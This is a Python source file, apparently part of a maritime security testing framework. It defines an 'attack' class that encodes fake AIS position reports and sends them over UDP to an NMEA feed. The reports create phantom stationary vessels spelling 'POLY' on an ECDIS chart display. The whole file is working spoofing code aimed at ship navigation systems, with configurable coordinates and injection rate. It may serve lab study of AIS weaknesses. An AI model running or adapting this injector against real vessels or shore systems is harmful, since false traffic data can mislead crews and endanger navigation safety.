import asyncio
import socket
from attacks import Attack, AttackNumberParameter
from settings import NMEA_HOST, NMEA_PORT, LISTEN_INTERFACE
from pyais.encode import encode_dict

class PolySpoofAttack(Attack):

  # Points hardcodés en coordonnées de grille (x, y, cap_degres).
  # Convention : x augmente vers l'EST, y augmente vers le SUD,
  # cap en degrés depuis le NORD, sens horaire (0 = Nord, 90 = Est).
  GRID_POINTS = [
    # --- P ---
    (0, 0, 180),
    (0, 4, 180),
    (0, 8, 0),
    (3, 1, 300),
    (3, 2.5, 240),

    # --- O ---
    (5, 4, 30),
    (6, 1, 60),
    (8, 0, 120),
    (10, 1, 150),
    (11, 4, 210),
    (10, 6, 240),
    (8, 8, 300),
    (6, 7, 330),

    # --- L ---
    (14, 0, 180),
    (14, 4, 180),
    (14, 8, 90),
    (18, 8, 270),

    # --- Y ---
    (20, 0, 155),
    (22, 3, 180),
    (24, 0, 205),
    (22, 8, 0),
  ]

  # Base MMSI : chaque bateau reçoit BASE_MMSI + index
  BASE_MMSI = 900000000

  INJECTION_HZ = 1.0
  SOG = 0.0  # bateaux immobiles

  def __init__(self):
    super().__init__(
      'poly_spoof',
      'Spoof "POLY" Fleet',
      'Injects fictitious AIS targets forming the word "POLY" on the ECDIS, anchored at a configurable origin',
      [
        AttackNumberParameter('origin_lat', 'Latitude of the grid origin (0,0)', True, min=-90, max=90, default=45.5088, step=0.0001),
        AttackNumberParameter('origin_lon', 'Longitude of the grid origin (0,0)', True, min=-180, max=180, default=-73.5878, step=0.0001),
        AttackNumberParameter('lat_step', 'Degrees of latitude per grid unit (south offset)', True, min=0.00001, max=1.0, default=0.0005, step=0.00001),
        AttackNumberParameter('lon_step', 'Degrees of longitude per grid unit (east offset)', True, min=0.00001, max=1.0, default=0.0005, step=0.00001),
      ]
    )

  def _grid_to_latlon(self, x: float, y: float, origin_lat: float, origin_lon: float, lat_step: float, lon_step: float):
    lat = origin_lat - (y * lat_step)
    lon = origin_lon + (x * lon_step)
    return lat, lon

  def _build_sentence_bytes(self, mmsi: int, lat: float, lon: float, sog: float, cog: float):
    data = {
      'type': 1,
      'mmsi': str(mmsi),
      'lat': float(lat),
      'lon': float(lon),
      'speed': float(sog),
      'course': float(cog),
      'heading': int(cog),
    }
    sentences = encode_dict(data, radio_channel='A', talker_id='AIVDM')
    if not sentences:
      return None
    return (sentences[0] + '\r\n').encode('ascii')

  async def run(self, origin_lat: float, origin_lon: float, lat_step: float, lon_step: float):
    loop = asyncio.get_running_loop()
    interval = 1.0 / self.INJECTION_HZ

    # Pré-calcul des positions lat/lon une seule fois (l'origine/les pas ne changent pas en cours d'attaque)
    ships = []
    for index, (x, y, cog) in enumerate(self.GRID_POINTS):
      lat, lon = self._grid_to_latlon(x, y, origin_lat, origin_lon, lat_step, lon_step)
      ships.append({
        'mmsi': self.BASE_MMSI + index,
        'lat': lat,
        'lon': lon,
        'cog': cog,
      })

    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP) as sock:
      sock.setblocking(False)
      sock.bind((LISTEN_INTERFACE, 0))

      while True:
        for ship in ships:
          try:
            sentence_bytes = self._build_sentence_bytes(ship['mmsi'], ship['lat'], ship['lon'], self.SOG, ship['cog'])
            if sentence_bytes is None:
              continue
            await loop.sock_sendto(sock, sentence_bytes, (NMEA_HOST.exploded, NMEA_PORT))
            self.logger.debug(f"Injected POLY ship MMSI {ship['mmsi']} at ({ship['lat']}, {ship['lon']})")
          except Exception as e:
            self.logger.error(f"Error encoding/sending AIS packet for {ship['mmsi']}: {e}")
        await asyncio.sleep(interval)